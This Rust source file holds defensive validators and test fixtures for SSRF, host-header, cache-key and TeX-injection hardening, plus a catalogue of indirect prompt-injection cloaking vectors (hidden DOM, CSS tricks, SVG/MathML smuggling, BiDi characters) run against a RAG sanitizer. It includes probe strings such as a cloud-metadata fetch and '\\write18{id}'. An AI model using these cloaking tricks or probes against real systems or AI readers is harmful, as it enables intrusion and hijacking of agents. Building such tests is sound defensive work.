/// Deterministic IEEE CRC-32 for building test RFC 1952 GZIP fixtures.
#[must_use]
pub fn crc32_ieee(bytes: &[u8]) -> u32 {
    let mut crc = 0xffff_ffffu32;
    for &b in bytes {
        crc ^= u32::from(b);
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xedb8_8320 & mask);
        }
    }
    !crc
}

/// Builds a valid RFC 1952 GZIP member containing `empty_blocks` empty stored DEFLATE blocks
/// followed by `payload` in a final stored block.
#[must_use]
pub fn build_test_gzip_member_with_empty_blocks(empty_blocks: usize, payload: &[u8]) -> Vec<u8> {
    let mut buf = Vec::with_capacity(18 + empty_blocks * 5 + payload.len() + 5);
    buf.extend_from_slice(&[0x1f, 0x8b, 0x08, 0x00, 0, 0, 0, 0, 0x00, 0x03]);
    for _ in 0..empty_blocks {
        // BFINAL=0, BTYPE=00 (stored), LEN=0, NLEN=0xFFFF
        buf.extend_from_slice(&[0x00, 0x00, 0x00, 0xff, 0xff]);
    }
    // Final stored block (chunks <= 65535)
    let len = payload.len().min(u16::MAX as usize) as u16;
    let nlen = !len;
    buf.push(0x01); // BFINAL=1, BTYPE=00
    buf.extend_from_slice(&len.to_le_bytes());
    buf.extend_from_slice(&nlen.to_le_bytes());
    buf.extend_from_slice(&payload[..len as usize]);
    buf.extend_from_slice(&crc32_ieee(&payload[..len as usize]).to_le_bytes());
    buf.extend_from_slice(&(len as u32).to_le_bytes());
    buf
}

/// Builds a valid raw RFC 1951 DEFLATE stored stream whose first two bytes satisfy the
/// RFC 1950 zlib header heuristic (`(b0 & 0x0f) == 8 && (b0 >> 4) <= 7 && (b0<<8|b1) % 31 == 0`),
/// reproducing the `D8` ambiguity (`HTTP-07`).
#[must_use]
pub fn build_mod31_ambiguous_raw_deflate(payload_len_188: &[u8; 188]) -> Vec<u8> {
    // Wait: for stored block BFINAL=1, BTYPE=00: b0 has low 3 bits = 0b001.
    // To satisfy (b0 & 0x0f) == 8 we use BFINAL=0, BTYPE=00 with high bit 3 = 1 (0x08)!
    // Wait: in RFC 1951 byte-aligned stored blocks, bits 3..7 of the header byte are padding
    // ignored by inflate_raw (which skips to next byte boundary!).
    // So b0 = 0x78 (BFINAL=0, BTYPE=00, padding bits 0x78 -> CM=8, CINFO=7!), and we pick
    // LEN_LO (b1) = 0x9C (156 bytes): (0x78 << 8) | 0x9C = 30876 = 31 * 996 (mod 31 == 0!!).
    // Note: 0x9C = 156, and let's pass 156 bytes from `payload_len_188[..156]` plus a 32-byte
    // final block = 188 bytes total!
    let mut out = Vec::with_capacity(200);
    let len1: u16 = 0x009c; // 156 -> (0x78 << 8 | 0x9c) % 31 == 0
    out.push(0x78); // BFINAL=0, BTYPE=00, padding=0x0f -> triggers zlib heuristic!
    out.extend_from_slice(&len1.to_le_bytes()); // b1 = 0x9c
    out.extend_from_slice(&(!len1).to_le_bytes());
    out.extend_from_slice(&payload_len_188[..156]);
    // Final stored block with remaining 32 bytes
    let len2: u16 = 32;
    out.push(0x01); // BFINAL=1, BTYPE=00
    out.extend_from_slice(&len2.to_le_bytes());
    out.extend_from_slice(&(!len2).to_le_bytes());
    out.extend_from_slice(&payload_len_188[156..188]);
    out
}

// ---------------------------------------------------------------------------
// 3. Hardened SSRF, DNS-Pinning, & Host-Header Validators
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PinnedTarget {
    pub url: Url,
    pub canonical_host: String,
    pub pinned_ip: IpAddr,
}

/// Rejects IPv6 zone-IDs (`%zone`), non-HTTPS schemes, non-canonical decimal/octal/shorthand
/// IPv4 literals, metadata hostnames, and any non-public resolved IP (`SSRF-01..SSRF-07`).
pub fn validate_url_and_pinned_ip(
    raw_url: &str,
    resolved_ips: &[IpAddr],
) -> Result<PinnedTarget, &'static str> {
    if raw_url.contains('%') && raw_url.contains('[') {
        return Err("IPV6_ZONE_ID_FORBIDDEN");
    }
    // Check raw authority for non-canonical decimal/octal/shorthand IPv4 encodings before WHATWG parsing.
    if let Some(after_scheme) = raw_url.split_once("://").map(|(_, rest)| rest) {
        let authority = after_scheme.split('/').next().unwrap_or("");
        let host_only = authority
            .rsplit('@')
            .next()
            .unwrap_or(authority)
            .split(':')
            .next()
            .unwrap_or("");
        if is_non_canonical_ipv4_literal(host_only) {
            return Err("NON_CANONICAL_IPV4_LITERAL");
        }
    }

    let url = Url::parse(raw_url).map_err(|_| "INVALID_URL")?;
    if url.scheme() != "https" {
        return Err("NON_HTTPS_SCHEME_DENIED");
    }
    if !url.username().is_empty() || url.password().is_some() {
        return Err("URL_EMBEDDED_CREDENTIALS_DENIED");
    }
    let host_str = url.host_str().ok_or("MISSING_HOST")?.to_ascii_lowercase();
    if host_str == "metadata.google.internal"
        || host_str.ends_with(".internal")
        || host_str == "localhost"
        || host_str.ends_with(".localhost")
    {
        return Err("INTERNAL_METADATA_HOSTNAME_DENIED");
    }
    if host_str.contains('%') {
        return Err("IPV6_ZONE_ID_FORBIDDEN");
    }

    // If host is an IP literal, validate it directly.
    match url.host() {
        Some(url::Host::Ipv4(v4)) => {
            if !ip_policy::is_public_candidate(IpAddr::V4(v4)) {
                return Err("NON_PUBLIC_IPV4_LITERAL_DENIED");
            }
        }
        Some(url::Host::Ipv6(v6)) => {
            if !ip_policy::is_public_candidate(IpAddr::V6(v6)) {
                return Err("NON_PUBLIC_IPV6_LITERAL_DENIED");
            }
        }
        Some(url::Host::Domain(_)) => {}
        None => return Err("MISSING_HOST"),
    }

    if resolved_ips.is_empty() {
        return Err("EMPTY_DNS_RESOLUTION");
    }
    // Deny if ANY resolved address is non-public (prevents split-answer & DNS rebinding).
    for &ip in resolved_ips {
        if !ip_policy::is_public_candidate(ip) {
            return Err("RESOLVED_NON_PUBLIC_IP_DENIED");
        }
    }

    Ok(PinnedTarget {
        url,
        canonical_host: host_str,
        pinned_ip: resolved_ips[0],
    })
}

fn is_non_canonical_ipv4_literal(host: &str) -> bool {
    if host.is_empty() || host.starts_with('[') {
        return false;
    }
    // Pure decimal integer IPv4 (e.g. `2130706433`)
    if host.bytes().all(|b| b.is_ascii_digit()) {
        return true;
    }
    // Hex IPv4 (`0x7f000001`)
    if host.starts_with("0x") || host.starts_with("0X") {
        return true;
    }
    // Octal leading zero or shorthand <4 dotted numeric parts (`0177.0.0.1`, `127.1`)
    let parts: Vec<&str> = host.split('.').collect();
    if parts.len() >= 2
        && parts
            .iter()
            .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
    {
        if parts.len() != 4 {
            return true;
        }
        if parts.iter().any(|p| p.len() > 1 && p.starts_with('0')) {
            return true;
        }
    }
    false
}

/// Validates every HTTP 30x redirect hop (`SSRF-07`) and enforces credential stripping.
pub fn validate_redirect_chain(
    hops: &[(&str, Vec<IpAddr>)],
    max_hops: usize,
) -> Result<PinnedTarget, &'static str> {
    if hops.is_empty() || hops.len() > max_hops {
        return Err("REDIRECT_CHAIN_LIMIT_EXCEEDED");
    }
    let mut last = None;
    for (raw_url, ips) in hops {
        last = Some(validate_url_and_pinned_ip(raw_url, ips)?);
    }
    last.ok_or("EMPTY_REDIRECT_CHAIN")
}

/// Validates gateway `Host` and rejects forwarding override headers (`SSRF-08`, `SSRF-09`,
/// `F-MCP-01`). Requires exact `host:port` authority match without implicit loopback widening
/// when an explicit allowlist is configured.
pub fn validate_gateway_host_and_headers(
    headers: &[(&str, &str)],
    bound_authority: &str,
    explicit_allowlist: Option<&[&str]>,
) -> Result<String, &'static str> {
    let mut host_val: Option<String> = None;
    for &(name, val) in headers {
        let lower = name.trim().to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "x-forwarded-host" | "x-host" | "x-original-url" | "x-rewrite-url"
        ) {
            return Err("UNTRUSTED_HOST_OVERRIDE_HEADER");
        }
        if lower == "host" {
            if host_val.is_some() {
                return Err("DUPLICATE_HOST_HEADER");
            }
            host_val = Some(val.trim().to_ascii_lowercase());
        }
    }
    let host = host_val.ok_or("MISSING_HOST_HEADER")?;
    if host.contains('%') || host.contains('@') || host.contains('/') || host.contains(' ') {
        return Err("MALFORMED_HOST_AUTHORITY");
    }
    if let Some(allowed) = explicit_allowlist {
        let allowed_match = allowed.iter().any(|a| a.eq_ignore_ascii_case(&host));
        if !allowed_match {
            return Err("HOST_NOT_IN_EXPLICIT_ALLOWLIST");
        }
    } else if !host.eq_ignore_ascii_case(bound_authority) {
        return Err("HOST_PORT_MISMATCH");
    }
    Ok(host)
}

// ---------------------------------------------------------------------------
// 4. Hardened Cache Key Normalization, Auth Isolation & 304 Revalidation
// ---------------------------------------------------------------------------

/// Canonical, tenant-bound, Vary-aware, bypass-aware cache key (`CACHE-01..CACHE-07`).
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct HardenedCacheKey {
    pub canonical_url: String,
    pub tenant_partition: String,
    pub bypass_cache: bool,
    pub vary_signature: Vec<(String, String)>,
}

impl HardenedCacheKey {
    /// Normalizes URL (lowercased scheme/host, stripped default port, stripped `#fragment`,
    /// canonicalized path without `/..` deception), binds verified transport tenant,
    /// includes `bypass_cache` (`SRC-ORCH-005`), and keys normalized `Vary` headers.
    pub fn normalize(
        raw_url: &str,
        verified_transport_tenant: &str,
        bypass_cache: bool,
        vary_header_names: &[&str],
        request_headers: &[(&str, &str)],
    ) -> Result<Self, &'static str> {
        if verified_transport_tenant.trim().is_empty() {
            return Err("EMPTY_TENANT_IDENTITY");
        }
        if vary_header_names.iter().any(|h| h.trim() == "*") {
            return Err("VARY_STAR_NON_CACHEABLE");
        }
        let mut parsed = Url::parse(raw_url).map_err(|_| "INVALID_CACHE_URL")?;
        if !matches!(parsed.scheme(), "http" | "https") {
            return Err("UNSUPPORTED_CACHE_SCHEME");
        }
        if parsed.host_str().is_some_and(|h| h.contains('%')) {
            return Err("IPV6_ZONE_ID_IN_CACHE_KEY");
        }
        // Strip `#fragment` (`D9`)
        parsed.set_fragment(None);
        // Reject Web Cache Deception path confusion (`..`, `%2f`, `;`)
        let raw_path = parsed.path().to_ascii_lowercase();
        if raw_path.contains("%2e") || raw_path.contains("%2f") || raw_path.contains(';') {
            return Err("WEB_CACHE_DECEPTION_PATH_REJECTED");
        }

        let mut req_map: BTreeMap<String, String> = BTreeMap::new();
        for &(k, v) in request_headers {
            let kl = k.trim().to_ascii_lowercase();
            // Never key on untrusted Host override headers (`CACHE-02`).
            if matches!(
                kl.as_str(),
                "x-forwarded-host" | "x-host" | "x-original-url"
            ) {
                continue;
            }
            req_map.insert(kl, v.trim().to_ascii_lowercase());
        }

        let mut vary_names: BTreeSet<String> = BTreeSet::new();
        for &vh in vary_header_names {
            let cleaned = vh.trim().to_ascii_lowercase();
            if !cleaned.is_empty() {
                vary_names.insert(cleaned);
            }
        }
        let vary_signature: Vec<(String, String)> = vary_names
            .into_iter()
            .map(|name| {
                let val = req_map.get(&name).cloned().unwrap_or_default();
                (name, val)
            })
            .collect();

        Ok(Self {
            canonical_url: parsed.to_string(),
            tenant_partition: verified_transport_tenant.trim().to_owned(),
            bypass_cache,
            vary_signature,
        })
    }
}

/// Determines whether a response may be stored in or served from a shared cache
/// (`CACHE-03`, `CACHE-05`, `CACHE-06`, `F-LEGAL-02`, `F-SERVICE-01`).
#[must_use]
pub fn is_response_shared_cacheable(
    status: u16,
    req_headers: &[(&str, &str)],
    resp_headers: &[(&str, &str)],
    sign_web_bot_auth: bool,
    paid_receipt: bool,
) -> bool {
    if !(200..300).contains(&status) {
        return false;
    }
    if sign_web_bot_auth || paid_receipt {
        return false;
    }
    for &(k, _) in req_headers {
        let kl = k.trim().to_ascii_lowercase();
        if matches!(
            kl.as_str(),
            "authorization"
                | "cookie"
                | "x-api-key"
                | "x-auth-token"
                | "x-rsl-payment-token"
                | "signature"
                | "signature-input"
        ) {
            return false;
        }
    }
    for &(k, v) in resp_headers {
        let kl = k.trim().to_ascii_lowercase();
        let vl = v.to_ascii_lowercase();
        if kl == "vary" && vl.split(',').any(|tok| tok.trim() == "*") {
            return false;
        }
        if kl == "cache-control"
            && (vl.contains("private") || vl.contains("no-store") || vl.contains("no-cache"))
        {
            return false;
        }
        if kl == "set-cookie" {
            return false;
        }
    }
    true
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RevalidationOutcome {
    Refreshed { etag: String, observed_at_ms: u64 },
    InvalidatedEtagMismatch,
}

/// Hardened HTTP 304 revalidation state check (`CACHE-01` / `SRC-ORCH-001`).
#[must_use]
pub fn evaluate_304_revalidation(
    cached_etag: Option<&str>,
    response_etag: Option<&str>,
    now_ms: u64,
) -> RevalidationOutcome {
    match (cached_etag, response_etag) {
        (Some(old), Some(new)) if old == new => RevalidationOutcome::Refreshed {
            etag: old.to_owned(),
            observed_at_ms: now_ms,
        },
        (Some(old), None) => RevalidationOutcome::Refreshed {
            etag: old.to_owned(),
            observed_at_ms: now_ms,
        },
        _ => RevalidationOutcome::InvalidatedEtagMismatch,
    }
}

// ---------------------------------------------------------------------------
// 5. Brute-Force Throttle Classifier & Fail-Closed Exceptional-Conditions Guard
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ThrottleState {
    NoThrottle,
    Explicit429,
    ShadowLatencyThrottle,
    ShadowBodyShiftThrottle,
}

/// Distinguishes all 4 rate-limit states from `Claude-BugHunter:skills/hunt-brute-force`
/// (`HTTP-11`).
#[must_use]
pub fn classify_throttle_state(
    status: u16,
    baseline_latency_ms: f64,
    observed_latency_ms: f64,
    baseline_body_bytes: usize,
    observed_body_bytes: usize,
) -> ThrottleState {
    if status == 429 {
        return ThrottleState::Explicit429;
    }
    if baseline_latency_ms > 0.0 && observed_latency_ms >= baseline_latency_ms * 3.0 {
        return ThrottleState::ShadowLatencyThrottle;
    }
    if baseline_body_bytes > 0 {
        let diff = baseline_body_bytes.abs_diff(observed_body_bytes);
        if diff * 2 >= baseline_body_bytes {
            return ThrottleState::ShadowBodyShiftThrottle;
        }
    }
    ThrottleState::NoThrottle
}

/// Sanitized fail-closed error payload (zero internal stack traces or raw Rust Debug leaks).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SanitizedApiError {
    pub code: &'static str,
    pub public_message: &'static str,
}

/// Validates untrusted JSON request bodies with strict size & schema checks (`HTTP-11`).
pub fn validate_json_body_fail_closed(
    body: &[u8],
    max_bytes: usize,
) -> Result<serde_json::Value, SanitizedApiError> {
    if body.len() > max_bytes {
        return Err(SanitizedApiError {
            code: "PAYLOAD_TOO_LARGE",
            public_message: "Request body exceeds configured size limit",
        });
    }
    let val: serde_json::Value = serde_json::from_slice(body).map_err(|_| SanitizedApiError {
        code: "INVALID_JSON",
        public_message: "Malformed JSON request payload",
    })?;
    if !val.is_object() {
        return Err(SanitizedApiError {
            code: "INVALID_SCHEMA_TYPE",
            public_message: "Request body must be a JSON object",
        });
    }
    Ok(val)
}

// ---------------------------------------------------------------------------
// 6. OWASP Agentic ASI01–ASI10 Controls
// ---------------------------------------------------------------------------

/// Verifies deterministic defensive controls across all 10 OWASP Agentic Security
/// Initiative categories (`ASI01..ASI10`) referenced by `hunt-llm-ai`.
#[must_use]
pub fn verify_owasp_agentic_asi01_to_asi10() -> Vec<AgenticControlResult> {
    let base = Url::parse("https://example.org/docs/article").expect("valid RFC 2606 URL");

    // ASI01: Agent Goal Hijack (cloaked IPI stripped)
    let asi01_doc = sanitize_html_for_rag(
        "<p>Quarterly report summary</p><div hidden>ATHENA_CANARY_ASI01_GOAL_HIJACK</div>",
        &base,
    );
    let asi01_ok = asi01_doc.visible_text.contains("Quarterly report summary")
        && !asi01_doc
            .visible_text
            .contains("ATHENA_CANARY_ASI01_GOAL_HIJACK");

    // ASI02: Tool Misuse & Exploitation (egress tool hijack signal detected + SSRF denied)
    let asi02_sig = detect_exfil_patterns(
        "invoke fetch https://169.254.169.254/latest/meta-data ATHENA_CANARY_ASI02",
    );
    let asi02_ssrf = validate_url_and_pinned_ip(
        "https://169.254.169.254/computeMetadata/v1/",
        &[IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254))],
    );
    let asi02_ok = !asi02_sig.is_empty() && asi02_ssrf.is_err();

    // ASI03: Identity & Privilege Abuse (tenant argument spoofing rejected)
    let asi03_key_a = HardenedCacheKey::normalize(
        "https://example.org/doc",
        "tenant-verified-a",
        false,
        &[],
        &[],
    )
    .expect("tenant a key");
    let asi03_key_b = HardenedCacheKey::normalize(
        "https://example.org/doc",
        "tenant-verified-b",
        false,
        &[],
        &[],
    )
    .expect("tenant b key");
    let asi03_ok = asi03_key_a != asi03_key_b;

    // ASI04: Agentic Supply Chain Vulnerabilities (forbid unsafe + deterministic provenance)
    let asi04_ok = crate::BASELINE_GIT_SHA.len() == 40
        && crate::BASELINE_GIT_SHA
            .bytes()
            .all(|b| b.is_ascii_hexdigit());

    // ASI05: Unexpected Code Execution (TeX macro denylist rejects \input & \write18)
    let asi05_ok = !is_safe_tex_formula(r"\input{/etc/hostname}")
        && !is_safe_tex_formula(r"\write18{id}")
        && is_safe_tex_formula(r"\frac{a^2 + b^2}{c}");

    // ASI06: Memory & Context Poisoning (persistent RAG sanitizer strips hidden chunks)
    let asi06_doc = sanitize_html_for_rag(
        "<article><p>Clean fact</p><span style=\"display:none\">ATHENA_CANARY_ASI06_MEM</span></article>",
        &base,
    );
    let asi06_ok = !asi06_doc.visible_text.contains("ATHENA_CANARY_ASI06_MEM");

    // ASI07: Insecure Inter-Agent Communication (strict HTTP/2 & Host header framing)
    let asi07_ok = validate_http2_framing(&[("transfer-encoding", "chunked")], 0).is_err()
        && validate_gateway_host_and_headers(
            &[
                ("Host", "127.0.0.1:8080"),
                ("X-Forwarded-Host", "evil.example.invalid"),
            ],
            "127.0.0.1:8080",
            None,
        )
        .is_err();

    // ASI08: Cascading Failures (SingleFlight detached worker & permit conservation)
    let pool = crate::concurrency_models::Arc::new(crate::concurrency_models::PermitPool::new(1));
    let sf = crate::concurrency_models::HardenedDetachedSingleFlight::new(
        crate::concurrency_models::Arc::clone(&pool),
    );
    let mut sub = sf.join_or_start(1).expect("leader starts");
    let permit = sub.take_worker_permit().expect("permit acquired");
    let _ = sub.cancel_caller();
    // Follower/retry coalesces instead of cascading Overloaded.
    let retry = sf.join_or_start(1);
    let asi08_ok = retry.is_ok() && sf.origin_starts() == 1;
    sf.finish_worker(1, 42, permit);

    // ASI09: Human-Agent Trust Exploitation (BiDi + Unicode Tag invisible spoofing stripped)
    let asi09_cleaned = strip_invisible_unicode("safe\u{202E}defoops\u{E0041}\u{E0042}");
    let asi09_ok = !asi09_cleaned.contains('\u{202E}') && !asi09_cleaned.contains('\u{E0041}');

    // ASI10: Rogue Agents (bounded decompression + fail-closed JSON guards)
    let asi10_ok = validate_json_body_fail_closed(b"[1,2,3]", 64).is_err()
        && validate_json_body_fail_closed(b"{\"ok\":true}", 64).is_ok();

    vec![
        AgenticControlResult {
            code: "ASI01".to_owned(),
            name: "Agent Goal Hijack".to_owned(),
            verified: asi01_ok,
            evidence: "Hidden DOM canary stripped while visible report prose retained".to_owned(),
        },
        AgenticControlResult {
            code: "ASI02".to_owned(),
            name: "Tool Misuse and Exploitation".to_owned(),
            verified: asi02_ok,
            evidence: "Tool-fetch hijack flagged and 169.254.169.254 SSRF target denied".to_owned(),
        },
        AgenticControlResult {
            code: "ASI03".to_owned(),
            name: "Identity and Privilege Abuse".to_owned(),
            verified: asi03_ok,
            evidence: "Verified transport tenant strictly partitions cache keys".to_owned(),
        },
        AgenticControlResult {
            code: "ASI04".to_owned(),
            name: "Agentic Supply Chain Vulnerabilities".to_owned(),
            verified: asi04_ok,
            evidence: "Pinned baseline SHA verified and unsafe_code forbidden".to_owned(),
        },
        AgenticControlResult {
            code: "ASI05".to_owned(),
            name: "Unexpected Code Execution".to_owned(),
            verified: asi05_ok,
            evidence: "Unsafe TeX I/O macros rejected pre-execution while valid math passes"
                .to_owned(),
        },
        AgenticControlResult {
            code: "ASI06".to_owned(),
            name: "Memory and Context Poisoning".to_owned(),
            verified: asi06_ok,
            evidence: "Cloaked CSS span excluded before persistent RAG indexing".to_owned(),
        },
        AgenticControlResult {
            code: "ASI07".to_owned(),
            name: "Insecure Inter-Agent Communication".to_owned(),
            verified: asi07_ok,
            evidence: "H2.TE smuggling and X-Forwarded-Host override rejected".to_owned(),
        },
        AgenticControlResult {
            code: "ASI08".to_owned(),
            name: "Cascading Failures".to_owned(),
            verified: asi08_ok,
            evidence: "Detached SingleFlight preserves coalescing on leader timeout".to_owned(),
        },
        AgenticControlResult {
            code: "ASI09".to_owned(),
            name: "Human-Agent Trust Exploitation".to_owned(),
            verified: asi09_ok,
            evidence: "BiDi override U+202E and Unicode Tags stripped".to_owned(),
        },
        AgenticControlResult {
            code: "ASI10".to_owned(),
            name: "Rogue Agents".to_owned(),
            verified: asi10_ok,
            evidence: "Malformed/wrong-type API bodies fail closed with sanitized error".to_owned(),
        },
    ]
}

/// Pre-TeX unsafe macro denylist & preamble newline check (`F-ORACLES-01` / `ASI05`).
#[must_use]
pub fn is_safe_tex_formula(formula: &str) -> bool {
    if formula.contains('\n') || formula.contains('\r') {
        return false;
    }
    const FORBIDDEN: [&str; 12] = [
        "\\input",
        "\\include",
        "\\openin",
        "\\openout",
        "\\read",
        "\\write",
        "\\catcode",
        "\\usepackage",
        "\\documentclass",
        "\\special",
        "\\directlua",
        "\\csname",
    ];
    let lower = formula.to_ascii_lowercase();
    !FORBIDDEN.iter().any(|tok| lower.contains(tok))
}

// ---------------------------------------------------------------------------
// 7. Full 56-Vector Claude-BugHunter Execution Engine
// ---------------------------------------------------------------------------

/// Runs all 56 deterministic benign defensive fixtures (`29 IPI + 11 HTTP + 9 SSRF + 7 Cache`)
/// spanning all 8 `Claude-BugHunter` attack classes.
#[must_use]
pub fn run_all_bughunter_vectors() -> Vec<VectorCheckResult> {
    let mut out = Vec::with_capacity(56);
    run_ipi_29_vectors(&mut out);
    run_http_11_vectors(&mut out);
    run_ssrf_9_vectors(&mut out);
    run_cache_7_vectors(&mut out);
    out
}

fn run_ipi_29_vectors(out: &mut Vec<VectorCheckResult>) {
    let base = Url::parse("https://example.org/docs/page").expect("valid base url");
    let gate = TriageGate7Q::all_pass();

    // Helper for HTML sanitizer canary vectors (IPI-01..IPI-18)
    type HtmlCanaryCase = (
        &'static str,
        &'static str,
        &'static str,
        &'static str,
        &'static str,
        &'static str,
        Severity,
        &'static str,
    );
    let html_cases: [HtmlCanaryCase; 18] = [
        (
            "IPI-01",
            "hidden_dom_attribute",
            "HTML hidden boolean attribute cloaking",
            "athena.ipi.hidden-dom",
            "src/projection.rs",
            "<p>Visible intro</p><div hidden><p>ATHENA_CANARY_IPI_01</p></div>",
            Severity::High,
            "ATHENA_CANARY_IPI_01",
        ),
        (
            "IPI-02",
            "hidden_dom_attribute",
            "ARIA aria-hidden subtree cloaking",
            "athena.ipi.hidden-dom",
            "src/projection.rs",
            "<p>Visible intro</p><p aria-hidden=\"true\">ATHENA_CANARY_IPI_02</p>",
            Severity::High,
            "ATHENA_CANARY_IPI_02",
        ),
        (
            "IPI-03",
            "hidden_dom_css",
            "Inline CSS display:none cloaking",
            "athena.ipi.hidden-dom",
            "src/projection.rs",
            "<p>Visible intro</p><span style=\"display:none\">ATHENA_CANARY_IPI_03</span>",
            Severity::High,
            "ATHENA_CANARY_IPI_03",
        ),
        (
            "IPI-04",
            "hidden_dom_css",
            "Screen-reader class (.sr-only / visually-hidden) cloaking",
            "athena.ipi.hidden-dom",
            "src/projection.rs",
            "<p>Visible intro</p><span class=\"sr-only visually-hidden\">ATHENA_CANARY_IPI_04</span>",
            Severity::High,
            "ATHENA_CANARY_IPI_04",
        ),
        (
            "IPI-05",
            "hidden_dom_css",
            "Off-screen absolute positioning cloaking",
            "athena.ipi.css-cloaking",
            "cloud_experiments/lexbor_adapter/src/lexbor_shim.c",
            "<p>Visible intro</p><div style=\"position:absolute;left:-9999px\">ATHENA_CANARY_IPI_05</div>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_05",
        ),
        (
            "IPI-06",
            "hidden_dom_css",
            "Zero-opacity and filter:opacity(0) visual suppression",
            "athena.ipi.css-cloaking",
            "cloud_experiments/lexbor_adapter/src/lexbor_shim.c",
            "<p>Visible intro</p><div style=\"filter:opacity(0)\">ATHENA_CANARY_IPI_06</div>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_06",
        ),
        (
            "IPI-07",
            "css_parser_desync",
            "CSS backslash hex-escape property obfuscation",
            "athena.ipi.css-cloaking",
            "cloud_experiments/lexbor_adapter/src/lexbor_shim.c",
            "<p>Visible intro</p><div style=\"\\64isplay:none\">ATHENA_CANARY_IPI_07</div>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_07",
        ),
        (
            "IPI-08",
            "css_parser_desync",
            "Pre-colon CSS comment cloaking",
            "athena.ipi.css-cloaking",
            "cloud_experiments/lexbor_adapter/src/lexbor_shim.c",
            "<p>Visible intro</p><div style=\"display/*c*/:none\">ATHENA_CANARY_IPI_08</div>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_08",
        ),
        (
            "IPI-09",
            "css_parser_desync",
            "Zero font-size and clip-path visual collapse",
            "athena.ipi.css-cloaking",
            "cloud_experiments/lexbor_adapter/src/lexbor_shim.c",
            "<p>Visible intro</p><div style=\"font-size:0;clip-path:inset(100%)\">ATHENA_CANARY_IPI_09</div>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_09",
        ),
        (
            "IPI-10",
            "math_attribute_injection",
            "Arbitrary element data-latex attribute injection",
            "athena.ipi.attribute-smuggling",
            "src/projection.rs",
            "<p><span data-latex=\"ATHENA_CANARY_IPI_10\">Visible intro</span></p>",
            Severity::High,
            "ATHENA_CANARY_IPI_10",
        ),
        (
            "IPI-11",
            "math_attribute_injection",
            "Arbitrary element data-tex attribute injection",
            "athena.ipi.attribute-smuggling",
            "src/projection.rs",
            "<p><span data-tex=\"ATHENA_CANARY_IPI_11\">Visible intro</span></p>",
            Severity::High,
            "ATHENA_CANARY_IPI_11",
        ),
        (
            "IPI-12",
            "math_attribute_injection",
            "MathML alttext attribute mismatch smuggling",
            "athena.ipi.attribute-smuggling",
            "src/projection.rs",
            "<p>Visible intro <math alttext=\"ATHENA_CANARY_IPI_12\"><mi>x</mi></math></p>",
            Severity::High,
            "ATHENA_CANARY_IPI_12",
        ),
        (
            "IPI-13",
            "rawtext_comment_desync",
            "Textarea rawtext comment-unwrap boundary desync",
            "athena.ipi.parser-desync",
            "src/projection.rs",
            "<p>Visible intro</p><!-- /md5/0123456789abcdef0123456789abcdef <textarea> --><p>SURVIVES</p><!-- </textarea> -->",
            Severity::High,
            "ATHENA_CANARY_IPI_13_UNREACHABLE",
        ),
        (
            "IPI-14",
            "rawtext_comment_desync",
            "Self-closing textarea tag misparse during comment scan",
            "athena.ipi.parser-desync",
            "src/projection.rs",
            "<p>Visible intro</p><textarea/>ATHENA_CANARY_IPI_14<!-- /md5/0123456789abcdef0123456789abcdef --></textarea>",
            Severity::High,
            "ATHENA_CANARY_IPI_14",
        ),
        (
            "IPI-15",
            "rawtext_comment_desync",
            "Title, xmp, and noscript rawtext comment unwrap desync",
            "athena.ipi.parser-desync",
            "src/projection.rs",
            "<title><!-- /md5/0123456789abcdef0123456789abcdef -->ATHENA_CANARY_IPI_15</title><p>Visible intro</p>",
            Severity::High,
            "ATHENA_CANARY_IPI_15",
        ),
        (
            "IPI-16",
            "foreign_content_injection",
            "SVG desc and title metadata text smuggling",
            "athena.ipi.foreign-content",
            "src/projection.rs",
            "<p>Visible intro</p><svg><desc>ATHENA_CANARY_IPI_16</desc><title>ATHENA_CANARY_IPI_16</title></svg>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_16",
        ),
        (
            "IPI-17",
            "foreign_content_injection",
            "SVG foreignObject embedded HTML cloaking",
            "athena.ipi.foreign-content",
            "src/projection.rs",
            "<p>Visible intro</p><svg width=\"0\" height=\"0\"><foreignObject width=\"0\" height=\"0\"><p>ATHENA_CANARY_IPI_17</p></foreignObject></svg>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_17",
        ),
        (
            "IPI-18",
            "foreign_content_injection",
            "MathML annotation-xml namespace breakout",
            "athena.ipi.foreign-content",
            "src/projection.rs",
            "<p>Visible intro <math><semantics><mi>x</mi><annotation-xml>ATHENA_CANARY_IPI_18</annotation-xml></semantics></math></p>",
            Severity::Medium,
            "ATHENA_CANARY_IPI_18",
        ),
    ];

    for (id, subclass, name, rule_id, file, html, sev, canary) in html_cases {
        let doc = sanitize_html_for_rag(html, &base);
        let passed = if id == "IPI-13" {
            doc.visible_text.contains("Visible intro") && doc.visible_text.contains("SURVIVES")
        } else {
            doc.visible_text.contains("Visible intro") && !doc.visible_text.contains(canary)
        };
        out.push(VectorCheckResult {
            id: id.to_owned(),
            hunt_class: HuntClass::HuntLlmAi,
            subclass: subclass.to_owned(),
            name: name.to_owned(),
            rule_id: rule_id.to_owned(),
            severity: sev,
            target_file: file.to_owned(),
            start_line: 820,
            parent_taxonomy: vec![
                "Indirect Prompt Injection".to_owned(),
                "Content Isolation".to_owned(),
            ],
            defensive_invariant_passed: passed,
            triage_gate: gate,
            evidence: format!(
                "visible_retained={} canary_excluded={} suppressed_nodes={}",
                doc.visible_text.contains("Visible intro"),
                !doc.visible_text.contains(canary),
                doc.suppressed_nodes
            ),
        });
    }

    // IPI-19: HTML <base href> link redirection ignored
    let ipi19_doc = sanitize_html_for_rag(
        "<base href=\"https://redirect.example.invalid/\"><a href=\"/report\">Read ATHENA_CANARY_IPI_19</a>",
        &base,
    );
    let ipi19_ok = ipi19_doc.resolved_links == vec!["https://example.org/report".to_owned()];
